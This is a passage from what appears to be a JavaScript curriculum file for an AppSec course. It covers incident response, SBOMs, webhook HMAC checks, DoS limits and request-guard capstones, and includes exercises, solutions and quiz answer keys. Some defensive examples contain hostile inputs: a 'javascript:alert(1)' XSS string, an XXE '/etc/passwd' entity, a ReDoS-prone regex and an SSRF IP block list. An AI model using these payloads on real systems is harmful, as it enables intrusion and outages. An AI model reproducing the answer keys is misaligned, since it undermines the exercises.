            { term: 'Forensic Preservation', definition: 'Capturing volatile logs/snapshots cleanly before destroying or rebooting compromised systems.' },
            { term: 'Eradication & Clean Rebuild', definition: 'Replacing tainted hosts strictly from verified immutable base images rather than trusting manual file cleanups.' }
          ],
          code: `function nextIrStep(stage) {
  const flow = {
    DETECTED: 'CONTAIN_AND_SNAPSHOT_LOGS',
    CONTAINED: 'ROTATE_KEYS_AND_PATCH_ROOT',
    ERADICATED: 'CLEAN_REDEPLOY_AND_MONITOR'
  };
  return flow[stage] || 'PREPARE_RUNBOOKS';
}
console.log(nextIrStep('DETECTED'), '->', nextIrStep('CONTAINED'));`,
          expectedOutput: `CONTAIN_AND_SNAPSHOT_LOGS -> ROTATE_KEYS_AND_PATCH_ROOT`,
          lineByLine: [
            { line: "DETECTED: 'CONTAIN_AND_SNAPSHOT_LOGS'", explanation: 'Stops active lateral spread via firewall isolation while preserving forensic timeline.' }
          ],
          exercise: {
            title: 'Incident Session Purge Planner',
            question: 'Return `"REVOKE_ALL_TOKENS"` if `secretCompromised === true`, else `"PATCH_ONLY_SCOPED"` (`boolean -> string`).',
            requirements: ['Distinguish leaked signing secret scope vs isolated benign bug'],
            starterCode: `function planCredentialReset(secretCompromised) {
  // Return 'REVOKE_ALL_TOKENS' or 'PATCH_ONLY_SCOPED'
}
console.log(planCredentialReset(true), planCredentialReset(false));`,
            hint: 'Return `secretCompromised ? "REVOKE_ALL_TOKENS" : "PATCH_ONLY_SCOPED"`.',
            testCases: [
              { input: '', expectedOutput: 'REVOKE_ALL_TOKENS PATCH_ONLY_SCOPED' }
            ],
            solutionCode: `function planCredentialReset(secretCompromised) {
  return secretCompromised ? 'REVOKE_ALL_TOKENS' : 'PATCH_ONLY_SCOPED';
}
console.log(planCredentialReset(true), planCredentialReset(false));`,
            solutionExplanation: 'Ensures compromised signing secrets trigger complete session/key invalidation.'
          },
          mcqs: [
            { q: 'Why isolate a breached VM’s network firewall FIRST rather than running `rm` / rebooting immediately?', opts: ['Saves CPU', 'Stops ongoing attacker exfiltration cleanly while keeping volatile logs and processes intact for root-cause forensics', 'Fixes SQLi', 'Skips key rotation'], ans: 1, exp: 'Blind reboot wipes volatile evidence and leaves entry holes unknown.' },
            { q: 'You fix an IDOR bug where attackers already harvested active refresh tokens yesterday. Must you also invalidate existing sessions/tokens?', opts: ['No, bug is fixed', 'YES — stolen credentials continue working until rotated or revoked!', 'Only change CSS', 'Clear CDN only'], ans: 1, exp: 'Patching code stops new thefts cleanly; revocation locks out old stolen tokens.' },
            { q: 'Why rebuild compromised hosts completely from clean immutable CI images instead of trying to manually delete rogue cron jobs?', opts: ['Smaller binary', 'Hidden rootkits, SSH keys, or kernel persistence backdoors can survive manual cleanup reliably', 'Avoids HTTPS', 'Faster DNS'], ans: 1, exp: 'Nuke-and-repave from trusted immutable images guarantees clean state.' },
            { q: 'What happens if you restore a pre-breach backup straight online WITHOUT patching the SQLi flaw?', opts: ['Encrypted safely', 'Automated exploit bots re-compromise the freshly restored box within hours', 'Improves SEO', 'Clears locks'], ans: 1, exp: 'Always eradicate entry vulnerability prior to recovery exposure.' },
            { q: 'Why prepare Incident Response runbooks and backup restoration drills BEFORE any breach hits?', opts: ['Paperwork only', 'Panic under outage stress drops when exact containment commands and contact roles are pre-tested', 'Halves DNS TTL', 'Replaces TLS'], ans: 1, exp: 'Preparation determines containment speed cleanly.' }
          ]
        },
        {
          id: 'sec-supply-sbom-signing',
          title: 'Build Provenance, Lockfiles & Open-Source Hygiene',
          chapterTitle: 'SBOM, Signed Releases & Maintainer Risks',
          difficulty: 'Intermediate',
          estimatedMinutes: 16,
          subtopics: ['Exact Hash Lockfiles', 'Typosquatting Defense', 'Deprecating Vulnerable Transitives', 'SBOM Visibility'],
          shortSummary: 'Guard software supply chains using strict lockfile hashes, dependency review tools, minimal packages, and SBOM visibility across releases.',
          whyImportant: 'Modern Node/Python apps inherit hundreds of upstream packages; one malicious postinstall script or compromised package compromises your entire CI pipeline.',
          realWorldUse: 'Generating CycloneDX SBOMs on container builds and reviewing new dependency PR diffs carefully.',
          explanation: [
            'Supply chain compromises hijack trusted upstream libraries, inject install-time scripts (`npm preinstall`), or exploit typosquatting.',
            'Defenses layer cleanly: commit integrity-hashed lockfiles (`npm ci`), restrict CI tokens (`read` by default), run automated CVE dependency PR bots (`Dependabot`), inspect newly introduced transitive footprints during code review, and track deployed packages via **SBOMs (Software Bill of Materials)**.'
          ],
          howItWorks: 'Inspect lockfile diffs in PR reviews cleanly, gate CI builds cleanly with audit policies, and store generated SBOM manifests alongside tagged container releases.',
          syntax: 'npm ci --ignore-scripts   # Strict lockfile hashes + disables lifecycle script exec!',
          keyRules: [
            'Audit `package-lock.json` surprises carefully during PR reviews (`why did installing a date picker add 45 new transitive packages?`).',
            'Maintain an accurate SBOM per release so critical zero-day CVEs (`Log4Shell`) query across deployed images in seconds.',
            'Prefer well-maintained single-responsibility dependencies with minimal transitive graphs.'
          ],
          commonMistakes: [
            'Auto-merging unreviewed major package upgrades with scripts enabled on privileged CI runners holding prod keys!'
          ],
          terminology: [
            { term: 'SBOM (Software Bill of Materials)', definition: 'Machine-readable inventory listing exact packages and versions baked into a build artifact.' },
            { term: 'Lifecycle Script Attack', definition: 'Malicious `postinstall` shell payload executing automatically when `npm install` fetches an infected package.' }
          ],
          code: `function sbomHasVulnerable(sbomPkgs, cveSet) {
  return sbomPkgs.filter(p => cveSet.has(\`\${p.name}@\${p.ver}\`)).map(p => p.name);
}
console.log(JSON.stringify(sbomHasVulnerable(
  [{ name: 'core', ver: '1.0.0' }, { name: 'xml-parse', ver: '2.1.0' }],
  new Set(['xml-parse@2.1.0'])
)));`,
          expectedOutput: `["xml-parse"]`,
          lineByLine: [
            { line: 'cveSet.has(`${p.name}@${p.ver}`)', explanation: 'Enables sub-second zero-day vulnerability impact audits across production releases without re-inspecting source.' }
          ],
          exercise: {
            title: 'PR Transitive Bloat Threshold Gate',
            question: 'Flag PRs introducing `addedTransitive > 25` unapproved packages as `"REVIEW_REQUIRED"`, else `"OK_LEAN"`.',
            requirements: ['Encourage lean dependency budgets during PR review'],
            starterCode: `function checkDepBudget(addedTransitive) {
  // Return 'REVIEW_REQUIRED' or 'OK_LEAN'
}
console.log(checkDepBudget(4), checkDepBudget(42));`,
            hint: 'Return `addedTransitive > 25 ? "REVIEW_REQUIRED" : "OK_LEAN"`.',
            testCases: [
              { input: '', expectedOutput: 'OK_LEAN REVIEW_REQUIRED' }
            ],
            solutionCode: `function checkDepBudget(addedTransitive) {
  return addedTransitive > 25 ? 'REVIEW_REQUIRED' : 'OK_LEAN';
}
console.log(checkDepBudget(4), checkDepBudget(42));`,
            solutionExplanation: 'Alerts reviewers cleanly before massive unvetted dependency subtrees enter production.'
          },
          mcqs: [
            { q: 'Why do security teams generate an SBOM alongside every release build?', opts: ['Pretty HTML', 'Lets teams instantly identify EVERY deployed container/service containing a newly announced CVE (`e.g., Log4j`) in seconds', 'Compresses SQL', 'Replaces TLS'], ans: 1, exp: 'Inventory traceability shrinks incident triage from days to minutes.' },
            { q: 'What dangerous code executes immediately on developer laptops during plain `npm install evil-pkg`?', opts: ['CSS animations', 'Arbitrary shell commands inside `package.json` `preinstall` / `postinstall` hooks!', 'SQL views', 'TypeScript linting'], ans: 1, exp: 'Disable install scripts on untrusted scans with `--ignore-scripts`.' },
            { q: 'Why run `npm ci` inside CI instead of `npm install`?', opts: ['Skips tests', 'Enforces exact committed `package-lock.json` hashes rather than resolving unpinned newer transitive minors silently', 'Deletes cache', 'Installs globals'], ans: 1, exp: 'Locks build inputs reproducibly against unvetted new releases.' },
            { q: 'What helps resist typosquatting packages (`expres` instead of `express`) cleanly?', opts: ['Blind terminal typing', 'Inspect lockfile diffs + package age/download provenance before committing', 'Always use `--force`', 'Disable HTTPS'], ans: 1, exp: 'Catching typo diffs in PRs stops rogue packages immediately.' },
            { q: 'Best practice for shared CI runners building untrusted fork PRs:', opts: ['Expose production AWS admin keys', 'Isolate unprivileged fork runners strictly with zero prod secrets (`pull_request` read-only permissions)', 'Run as root', 'Disable logs'], ans: 1, exp: 'Prevents malicious fork PR edits from exfiltrating CI secrets.' }
          ]
        },
        {
          id: 'sec-api-webhooks-hmac',
          title: 'Securing Webhooks: HMAC Signatures & Replay Windows',
          chapterTitle: 'Verifying Webhook Signatures & Timestamp Tolerance',
          difficulty: 'Intermediate',
          estimatedMinutes: 18,
          subtopics: ['HMAC-SHA256 Raw Body Verification', 'Replay Protection Timestamps', 'Constant-Time Signature Check', 'Fast Async Queuing'],
          shortSummary: 'Verify third-party payment/webhook callbacks (`Stripe, GitHub`) using constant-time HMAC signatures over exact raw bytes and reject stale replay timestamps.',
          whyImportant: 'Parsing JSON first (`JSON.stringify(req.body)`) changes whitespace/key formatting breaking HMAC checks, while omitting timestamp tolerances enables replay attacks!',
          realWorldUse: 'Validating Stripe `Stripe-Signature: t=...,v1=...` webhooks cleanly before provisioning paid SaaS plans.',
          explanation: [
            'Anyone can discover a `/webhooks/stripe` POST URL and send `{ "event": "payment_succeeded" }`! Providers solve this cleanly with **HMAC-SHA256** keyed digests computed over **`"${timestamp}.${rawBodyBytes}"`** using a shared webhook signing secret.',
            'Always hash exact raw request bytes (`NOT re-stringified req.body`), compare signatures using **`timingSafeEqual`**, and reject timestamps older than `5 minutes` (`|now - t| > 300`) so captured valid requests cannot replay endlessly later.'
          ],
          howItWorks: 'Verify `|now - ts| <= 300`, compute `expectedSig` against `"ts." + rawBody` safely, compare in constant time, deduplicate `event.id` idempotently, and enqueue processing cleanly.',
          syntax: 'Signed Payload = `${timestamp}.${rawBody}` -> Constant-Time HMAC === HeaderSig & |now - ts| <= 300',
          keyRules: [
            'Verify webhook HMAC against the unparsed raw byte payload before JSON parsing.',
            'Enforce a strict freshness timestamp window (`<= 300s`) AND deduplicate processed event IDs against replay attacks.',
            'Always compare signature strings with constant-time XOR checks (`timingSafeEqual`), never plain `===`.'
          ],
          commonMistakes: [
            'Checking `if (req.headers["stripe-signature"])` existence only without verifying the cryptographic digest!'
          ],
          terminology: [
            { term: 'Webhook Replay Attack', definition: 'Resending an old valid signed webhook payload repeatedly unless guarded by timestamp windows + event ID deduplication.' },
            { term: 'Raw Payload Binding', definition: 'Computing HMAC directly on original HTTP body bytes before JSON parsers alter spacing or key order.' }
          ],
          code: `function verifyWebhookEnvelope(nowSec, headerTs, sigMatch, seenEvents, eventId) {
  if (Math.abs(nowSec - headerTs) > 300) return 'REJECT_STALE_REPLAY';
  if (!sigMatch) return 'REJECT_BAD_HMAC';
  if (seenEvents.has(eventId)) return 'IGNORED_DUPLICATE';
  seenEvents.add(eventId);
  return 'WEBHOOK_ACCEPTED';
}
const seen = new Set();
console.log(verifyWebhookEnvelope(1000, 950, true, seen, 'evt_1'), verifyWebhookEnvelope(1000, 950, true, seen, 'evt_1'));`,
          expectedOutput: `WEBHOOK_ACCEPTED IGNORED_DUPLICATE`,
          lineByLine: [
            { line: 'if (Math.abs(nowSec - headerTs) > 300) return "REJECT_STALE_REPLAY";', explanation: 'Closes stale replay attacks cleanly while allowing normal 5-minute clock skew.' }
          ],
          exercise: {
            title: 'Replay Skew Tolerance Validator',
            question: 'Return `"FRESH"` if `Math.abs(nowSec - headerTs) <= 300` AND `headerTs > 0`, else `"STALE_REJECTED"`.',
            requirements: ['Verify positive timestamp and tight 5-minute window'],
            starterCode: `function isFreshWebhook(nowSec, headerTs) {
  // Enforce headerTs > 0 and |now - ts| <= 300
}
console.log(isFreshWebhook(10000, 9800), isFreshWebhook(10000, 9000));`,
            hint: 'Return `headerTs > 0 && Math.abs(nowSec - headerTs) <= 300 ? "FRESH" : "STALE_REJECTED"`.',
            testCases: [
              { input: '', expectedOutput: 'FRESH STALE_REJECTED' }
            ],
            solutionCode: `function isFreshWebhook(nowSec, headerTs) {
  return headerTs > 0 && Math.abs(nowSec - headerTs) <= 300 ? 'FRESH' : 'STALE_REJECTED';
}
console.log(isFreshWebhook(10000, 9800), isFreshWebhook(10000, 9000));`,
            solutionExplanation: 'Prevents attackers from re-submitting valid signed traffic hours later.'
          },
          mcqs: [
            { q: 'Why does Express webhook verification pass when computed on `req.rawBody`, yet FAIL mysteriously after `JSON.stringify(req.body)`?', opts: ['TLS removes keys', 'Re-stringifying strips original whitespace/escaping/key ordering, shifting the exact HMAC bytes cleanly!', 'HMAC ignores JSON', 'UTF-16 error'], ans: 1, exp: 'HMAC matches byte-for-byte — bind verification strictly to raw request stream buffers.' },
            { q: 'Why embed timestamp `t` INSIDE the HMAC signed string (`"${t}.${body}"`) paired with a 5-minute check?', opts: ['Logs clock', 'Prevents attackers from altering `t` on captured old webhooks to defeat freshness expiry!', 'Shorter payload', 'Compresses header'], ans: 1, exp: 'Binding `t` cryptographically binds freshness integrity.' },
            { q: 'Inside the 5-minute freshness window, what stops someone from replaying the exact same genuine webhook 10 times?', opts: ['Longer timeouts', 'Idempotently recording unique `event.id` in Redis/SQL unique constraint and skipping duplicates!', 'CORS', 'CSP'], ans: 1, exp: 'Timestamp window + seen `event.id` achieves complete replay immunity.' },
            { q: 'Why ACK `200 OK` webhooks immediately after verifying signature & queuing instead of running 10-second PDF generation inline?', opts: ['No reason', 'Providers time out slow webhooks and automatically retry, triggering wasted flood retries!', 'JSON limit', 'HTTP/2 error'], ans: 1, exp: 'Verify signature -> enqueue durably -> return `200 OK` quickly.' },
            { q: 'Compare `Stripe-Signature` digest vs expected HMAC strictly via:', opts: ['`sig === exp`', 'Constant-time equality (`crypto.timingSafeEqual`) checking equal buffer lengths cleanly first', 'Regex match', '`startsWith`'], ans: 1, exp: 'Eliminates prefix timing oracle leaks.' }
          ]
        },
        {
          id: 'sec-dos-regex-zipbombs',
          title: 'Application DoS Defense: Size Caps, ReDoS & Zip/Decompression Bombs',
          chapterTitle: 'Payload Limits, Stream Caps & Algorithmic DoS',
          difficulty: 'Intermediate',
          estimatedMinutes: 17,
          subtopics: ['JSON / Upload Body Limits', 'Nested ReDoS Prevention', 'Decompression Zip Bombs', 'GraphQL / Pagination Upper Caps'],
          shortSummary: 'Protect availability against single-request Algorithmic DoS attacks using hard HTTP body limits, pagination caps, safe regexes, and streamed decompression byte counters.',
          whyImportant: 'A single tiny `42 KB` uploaded `.zip` file decompresses cleanly into `4.5 GB` (`Zip Bomb`), and one `?limit=99999999` query OOMs an entire microservice!',
          realWorldUse: 'Clamping `?limit <= 100` globally, capping `express.json({ limit: "1mb" })`, and aborting decompressed streams past max quota.',
          explanation: [
            '**Application-Layer DoS** needs zero botnet — ONE tiny crafted request exhausts CPU or RAM: huge uncompressed HTTP bodies, nested XML entity expansion (**Billion Laughs**), **Zip Bombs** (a `10 KB` archive inflating to gigabytes of zeroes), nested **ReDoS** regexes, or unbounded `?limit=10000000` queries!',
            'Enforce hard ceilings at ingress: clamp pagination limits (`Math.min(100, Math.max(1, reqLimit))`), keep body parsers <= 1 MB unless uploading presigned S3 blobs, count **actual decompressed bytes** mid-stream, and disable XML external entities (`XXE`).'
          ],
          howItWorks: 'Clamp numeric limits at schema validation, cap compressed archive output bytes dynamically while inflating streams, and strip/disable XML DTD entity expansion completely.',
          syntax: 'Pagination Clamp: const safeLimit = Math.min(100, Math.max(1, Number(q.limit) || 20));\nDecompression: track outputBytes += chunk.length; if (outputBytes > MAX_BYTES) abort!',
          keyRules: [
            'Always enforce BOTH compressed upload size limits AND total expanded output byte quotas when decompressing `.gz`/`.zip` archives!',
            'Clamp every public list `?limit` parameter to a safe upper ceiling (`<= 100`).',
            'Disable external DTD/entity resolution completely inside XML parsers (`anti-XXE`).'
          ],
          commonMistakes: [
            'Validating ONLY `uploadedZipFile.size <= 5 MB` before calling `unzipAll()` cleanly into server memory — letting a `5 MB` Zip Bomb expand into `10 GB` and OOM the host!'
          ],
          terminology: [
            { term: 'Zip / Decompression Bomb', definition: 'Tiny highly compressed file inflating into gigabytes of output to OOM server memory or fill disks.' },
            { term: 'XXE (XML External Entity)', definition: 'XML parser flaw letting untrusted DTD declarations read local `/etc/passwd` files or trigger SSRF.' },
            { term: 'Pagination Ceiling Clamping', definition: 'Bounding `?limit` server-side (`<= 100`) so clients cannot demand million-row memory dumps in 1 request.' }
          ],
          code: `function clampPageLimit(rawLimit, maxLimit = 100, defLimit = 20) {
  const n = Number(rawLimit);
  if (!Number.isFinite(n) || n < 1) return defLimit;
  return Math.min(maxLimit, Math.floor(n));
}
console.log(clampPageLimit('99999999'), clampPageLimit('-5'), clampPageLimit('25'));`,
          expectedOutput: `100 20 25`,
          lineByLine: [
            { line: 'return Math.min(maxLimit, Math.floor(n));', explanation: 'Neutralizes unbounded memory-exhaustion queries (`?limit=99999999`) cleanly at validation.' }
          ],
          exercise: {
            title: 'Streaming Decompression Quota Guard',
            question: 'Write `decompressStreamSafe(chunkSizes, maxBytes)`: sum chunks stopping immediately and throwing/returning `"ABORT_ZIP_BOMB"` if running sum exceeds `maxBytes`, else `"OK_BYTES:<sum>"`.',
            requirements: ['Aborts streaming decompression before full Zip Bomb OOM expansion'],
            starterCode: `function decompressStreamSafe(chunkSizes, maxBytes) {
  // Accumulate bytes and abort the moment total > maxBytes
}
console.log(decompressStreamSafe([100, 200, 150], 500), decompressStreamSafe([100, 300, 400], 500));`,
            hint: 'Loop chunk sizes keeping `total += c`; if `total > maxBytes` return `"ABORT_ZIP_BOMB"`.',
            testCases: [
              { input: '', expectedOutput: 'OK_BYTES:450 ABORT_ZIP_BOMB' }
            ],
            solutionCode: `function decompressStreamSafe(chunkSizes, maxBytes) {
  let total = 0;
  for (const c of chunkSizes) {
    total += c;
    if (total > maxBytes) return 'ABORT_ZIP_BOMB';
  }
  return \`OK_BYTES:\${total}\`;
}
console.log(decompressStreamSafe([100, 200, 150], 500), decompressStreamSafe([100, 300, 400], 500));`,
            solutionExplanation: 'Counting live decompressed output streams neutralizes recursive and high-ratio Zip Bombs cleanly.'
          },
          mcqs: [
            { q: 'Why does checking `file.size <= 1 MB` BEFORE extracting an uploaded `.zip` file NOT prevent OOM server crashes?', opts: ['ZIP skips size', 'Highly repetitive zeroes compress `1,000:1+`, allowing a `500 KB` Zip Bomb to expand cleanly into gigabytes unless expanded stream bytes are capped!', 'UTF-8 error', 'SQL lock'], ans: 1, exp: 'Track cumulative uncompressed bytes dynamically mid-stream and abort above quota.' },
            { q: 'Public endpoint `GET /api/orders?limit=${req.query.limit}` without an upper clamp (`Math.min(100, ...)`) fails under:', opts: ['CSS overflow', 'Single-request Memory/DB exhaustion DoS (`?limit=50000000` dumps entire table into Node RAM!)', 'SameSite error', 'No TLS'], ans: 1, exp: 'Always clamp max page sizes strictly on the backend.' },
            { q: 'What dangerous capability triggers XXE (`XML External Entity`) vulnerabilities in legacy XML parsers?', opts: ['Too many attributes', 'Resolving untrusted external DTD `SYSTEM "file:///etc/passwd"` or HTTP SSRF URLs inside XML headers', 'JSON commas', 'UTF-16'], ans: 1, exp: 'Disable DTD / external entities explicitly in every XML parser.' },
            { q: 'How does 1 single malicious username string crash a single-threaded Node.js Express event loop for 60 seconds?', opts: ['Missing semi-colon', 'Triggering exponential backtracking inside a vulnerable nested ReDoS regex like `/^([a-zA-Z0-9]+)*$/`', 'Short TTL', 'Base64 padding'], ans: 1, exp: 'Audit regex quantifiers to avoid nested repetitions.' },
            { q: 'Why set explicit low JSON body caps (`100 KB–1 MB`) globally instead of `100 MB`?', opts: ['JSON breaks past 2 MB', 'Parsing giant nested JSON blocks synchronous main thread CPU and allocates massive heap trees per request', 'Slows DNS', 'Expires cookies'], ans: 1, exp: 'Route large file uploads cleanly to S3 presigned URLs instead of JSON APIs.' }
          ]
        }
      ]
    },
    {
      id: 'sec-m5-projects-interview',
      title: 'Module 5: Security Engineering Labs & AppSec Interviews',
      description: 'Build defensive sanitization, auth-guard, and audit scanners while mastering AppSec threat-modeling and vulnerability code-review interviews.',
      topics: [
        {
          id: 'sec-proj-request-sanitizer',
          title: 'Project: Combined Request Guard (IDOR + SSRF + URL Sanitizer)',
          chapterTitle: 'Capstone: Multi-Layer Input & AuthZ Firewall',
          difficulty: 'Intermediate',
          estimatedMinutes: 22,
          subtopics: ['Combined SSRF IP Check', 'Tenant IDOR Enforcement', 'Safe External URL & HTML Sanitizer'],
          shortSummary: 'Build a unified security request-guard module validating tenant ownership, rejecting SSRF private IPs, and stripping `javascript:` schemes cleanly.',
          whyImportant: 'Combining multiple orthogonal defenses in real code turns security rules into reusable middleware reflexes.',
          realWorldUse: 'Reusable Express/Fastify security utility helper suites.',
          explanation: [
            'Real API gateways enforce clean defense pipelines before hitting business databases: (1) authenticate session & check tenant `orgId === doc.orgId` (`anti-IDOR`); (2) verify outbound webhook URLs against private RFC 1918/169.254 IPs (`anti-SSRF`); (3) whitelist profile URL schemes strictly (`http/https` anti-XSS).',
            'Centralizing checks guarantees consistent fail-closed behavior across every route.'
          ],
          howItWorks: 'Compose pure deterministic validators returning clear status codes and blocking unsafe inputs before persistence or network dialing.',
          syntax: 'Guard Pipeline: Session Org Match -> Webhook Non-Private IP -> Allowed HTTP/HTTPS Scheme',
          keyRules: [
            'Fail closed cleanly on parse exceptions (`try { new URL(...) } catch -> deny`).',
            'Keep tenant ownership checks adjacent to query scope cleanly.'
          ],
          commonMistakes: [
            'Returning permissive defaults inside `catch` blocks (`catch { return true; }` — fatal fail-open!).'
          ],
          terminology: [
            { term: 'Fail-Closed Catch', definition: 'Ensuring unexpected parse/validation exceptions reject input cleanly instead of returning `true`.' }
          ],
          code: `function runSecurityGuard(actor, targetDoc, webhookIp, linkUrl) {
  if (!actor || actor.orgId !== targetDoc.orgId) return 'BLOCK:IDOR';
  const [a, b] = webhookIp.split('.').map(Number);
  if (a === 127 || a === 10 || (a === 169 && b === 254) || (a === 192 && b === 168)) return 'BLOCK:SSRF';
  let okUrl = false;
  try { const u = new URL(linkUrl); okUrl = u.protocol === 'https:'; } catch { okUrl = false; }
  return okUrl ? 'ALLOW_SAFE' : 'BLOCK:XSS_URL';
}
console.log(runSecurityGuard({ orgId: 'o1' }, { orgId: 'o1' }, '93.184.216.34', 'https://example.com'));
console.log(runSecurityGuard({ orgId: 'o1' }, { orgId: 'o1' }, '169.254.169.254', 'https://example.com'));`,
          expectedOutput: `ALLOW_SAFE
BLOCK:SSRF`,
          lineByLine: [
            { line: 'catch { okUrl = false; }', explanation: 'Fails closed reliably if malformed strings throw URL parse errors.' }
          ],
          exercise: {
            title: 'Safe HTML + SchemeSanitizer Combo',
            question: 'Verify `runSecurityGuard` blocks `javascript:alert(1)` cleanly as `"BLOCK:XSS_URL"` when `orgId` and IP pass.',
            requirements: ['Test complete guard pass through to final URL protocol validation'],
            starterCode: `function checkJsUrlBlock() {
  // Reuse guard invariants on ('o1', 'o1', '1.1.1.1', 'javascript:alert(1)')
}
console.log(checkJsUrlBlock());`,
            hint: 'Parse `new URL(u)` inside `try/catch`, require `protocol === "https:"`.',
            testCases: [
              { input: '', expectedOutput: 'BLOCK:XSS_URL' }
            ],
            solutionCode: `function checkJsUrlBlock() {
  let ok = false;
  try { ok = new URL('javascript:alert(1)').protocol === 'https:'; } catch { ok = false; }
  return ok ? 'ALLOW_SAFE' : 'BLOCK:XSS_URL';
}
console.log(checkJsUrlBlock());`,
            solutionExplanation: 'URL protocol checks neutralize dangerous XSS script links cleanly.'
          },
          mcqs: [
            { q: 'Why MUST any `catch` block inside a security validator set `allowed = false` rather than ignoring errors?', opts: ['No reason', 'Malformed/crafted inputs throwing parser errors would bypass validation if `catch` failed open!', 'Saves RAM', 'Helps CSS'], ans: 1, exp: 'Fail closed cleanly on every exception.' },
            { q: 'Which order runs cleanly before hitting downstream webhook dials or DB updates?', opts: ['Execute DB then check auth', 'Authenticate + Tenant AuthZ -> Sanitize/Validate inputs & IP -> Persist/Dispatch', 'Log headers first', 'Skip URL checks'], ans: 1, exp: 'Unauthenticated/unauthorized calls reject immediately before parsing payloads or dialing.' },
            { q: 'Why require `https:` specifically on production outbound webhook targets unless explicitly testing local?', opts: ['Pretty green lock', 'Protects outgoing webhook secrets and customer payloads cleanly against MitM tampering/eavesdropping', 'Skips DNS', 'No port needed'], ans: 1, exp: 'Encrypts webhook payloads and HMAC signatures in transit.' },
            { q: 'What protects both `/var/uploads` AND sibling paths `/var/uploads_secret` identically?', opts: ['Checking `path.startsWith(root + "/")` after canonical resolution', 'Checking `indexOf`', 'Splitting spaces', 'Regex strips'], ans: 0, exp: 'Enforces exact directory boundary slash.' },
            { q: 'Combining Prepared SQL, CSP, SameSite=Lax, Argon2id, and RBAC exemplifies:', opts: ['Single-point defense', 'Defense in Depth across storage, browser, network, and access boundaries', 'Premature optimization', 'Zero logging'], ans: 1, exp: 'Independent barriers reinforce overall resilience.' }
          ]
        },
        {
          id: 'sec-proj-audit-pipeline',
          title: 'Project: Security Log Redactor & Header Hardening Checker',
          chapterTitle: 'Capstone: Audit Redactor & Header Scanner',
          difficulty: 'Intermediate',
          estimatedMinutes: 21,
          subtopics: ['Header Secret Scrubbing', 'CRLF Audit Safe Logs', 'Edge Header Compliance Check'],
          shortSummary: 'Build a security-audit pipeline redacting `Authorization`/`Cookie`/secret body fields, sanitizing log lines against CRLF forgery, and grading edge headers.',
          whyImportant: 'Automated log scrubbing and edge compliance scripts prevent silent credential leaks and misconfigured staging headers before deploy.',
          realWorldUse: 'Adding pre-prod AppSec gate checks inside Express middleware and CI checks.',
          explanation: [
            'Combining header redaction, body field masking (`password, token, apiKey`), CRLF control escaping, and edge response header auditing (`HSTS, nosniff, CSP`) covers core operational hygiene cleanly.',
            'Running uniform automated audits removes human forgetfulness across releases.'
          ],
          howItWorks: 'Mask keys case-insensitively inside cloned telemetry objects and check lowercased security headers against baseline requirements.',
          syntax: 'Audit Middleware = redactKeys + escapeControlChars + verifySecurityHeaders',
          keyRules: [
            'Normalize header key casing (`k.toLowerCase()`) before matching redaction rules (`Authorization` vs `authorization`).',
            'Clone input objects cleanly so redaction never strips active request headers downstream!'
          ],
          commonMistakes: [
            'Mutating live `req.headers.authorization = "[REDACTED]"` BEFORE passing `req` downstream to auth verification middleware!'
          ],
          terminology: [
            { term: 'Non-Mutating Redaction', definition: 'Masking sensitive fields cleanly inside cloned audit copies while preserving intact runtime request headers.' }
          ],
          code: `function auditPipeline(headers, body, respHeaders) {
  const safeH = {};
  for (const [k, v] of Object.entries(headers)) {
    const l = k.toLowerCase();
    safeH[k] = (l === 'authorization' || l === 'cookie') ? '[REDACTED]' : v;
  }
  const safeB = { ...body };
  for (const secretKey of ['password', 'token']) if (secretKey in safeB) safeB[secretKey] = '[REDACTED]';
  const hdrsOk = Boolean(respHeaders['x-content-type-options'] && respHeaders['strict-transport-security']);
  return JSON.stringify({ safeH, safeB, hdrsOk });
}
console.log(auditPipeline({ Authorization: 'Bearer x', Accept: 'json' }, { user: 'amy', password: 'pw' }, { 'x-content-type-options': 'nosniff', 'strict-transport-security': 'max-age=31536000' }));`,
          expectedOutput: `{"safeH":{"Authorization":"[REDACTED]","Accept":"json"},"safeB":{"user":"amy","password":"[REDACTED]"},"hdrsOk":true}`,
          lineByLine: [
            { line: 'const safeH = {}; const safeB = { ...body };', explanation: 'Clones request maps before redacting so downstream handlers still inspect real tokens.' }
          ],
          exercise: {
            title: 'Verify Original Request Mutation Freedom',
            question: 'Write `redactCopy(obj)` returning a new copy with `secret` masked to `"[REDACTED]"` while confirming `original.secret` stays untouched (`"topsecret"`).',
            requirements: ['Clone cleanly prior to masking secret fields'],
            starterCode: `function redactCopy(obj) {
  // Mask 'secret' in shallow clone without mutating obj
}
const orig = { id: 1, secret: 'topsecret' };
const redacted = redactCopy(orig);
console.log(redacted.secret, orig.secret);`,
            hint: 'Return `{ ...obj, ...(obj.secret ? { secret: "[REDACTED]" } : {}) }`.',
            testCases: [
              { input: '', expectedOutput: '[REDACTED] topsecret' }
            ],
            solutionCode: `function redactCopy(obj) {
  const copy = { ...obj };
  if ('secret' in copy) copy.secret = '[REDACTED]';
  return copy;
}
const orig = { id: 1, secret: 'topsecret' };
const redacted = redactCopy(orig);
console.log(redacted.secret, orig.secret);`,
            solutionExplanation: 'Preserves intact credentials for auth logic while keeping central logs clean.'
          },
          mcqs: [
            { q: 'Why MUST log redaction clone `req.headers` instead of overwriting `req.headers.authorization` directly?', opts: ['Saves RAM', 'Mutating the live request destroys the real token before downstream AuthN middleware can inspect it!', 'CSS breaks', 'Fails JSON'], ans: 1, exp: 'Log serializers run cleanly alongside active request flows only via copies.' },
            { q: 'Why match HTTP header keys case-insensitively (`k.toLowerCase()`) during redaction?', opts: ['Pretty formatting', 'HTTP/1.1 & HTTP/2 allow varying header casing (`Authorization` vs `authorization`), bypassing case-exact checks!', 'Faster loops', 'Handles UTF-16'], ans: 1, exp: 'Lowercasing catches both proxies and browsers consistently.' },
            { q: 'Essential check paired with `X-Content-Type-Options: nosniff` on reverse proxies:', opts: ['`Strict-Transport-Security` + `Content-Security-Policy`', '`Allow-All`', '`Server: Apache`', '`Expires: 0`'], ans: 0, exp: 'Combined transport + content + framing protections harden web apps broadly.' },
            { q: 'If log redaction fails to scrub `token` fields before CloudWatch export, impact:', opts: ['Zero impact', 'Read-only monitoring viewers gain live session tokens allowing immediate account impersonation!', 'Slows SQL', 'Fixes XSS'], ans: 1, exp: 'Log aggregators broaden credential exposure across teams.' },
            { q: 'Safest default serialization helper before saving untrusted inputs into audit strings:', opts: ['Raw `\\n` string concat', '`JSON.stringify` escaping control characters cleanly onto one structured log record', 'HTML escaping only', 'YAML anchors'], ans: 1, exp: 'Neutralizes CRLF log injection cleanly.' }
          ]
        },
        {
          id: 'sec-interview-code-review',
          title: 'Security Code-Review & AppSec Interview Scenarios',
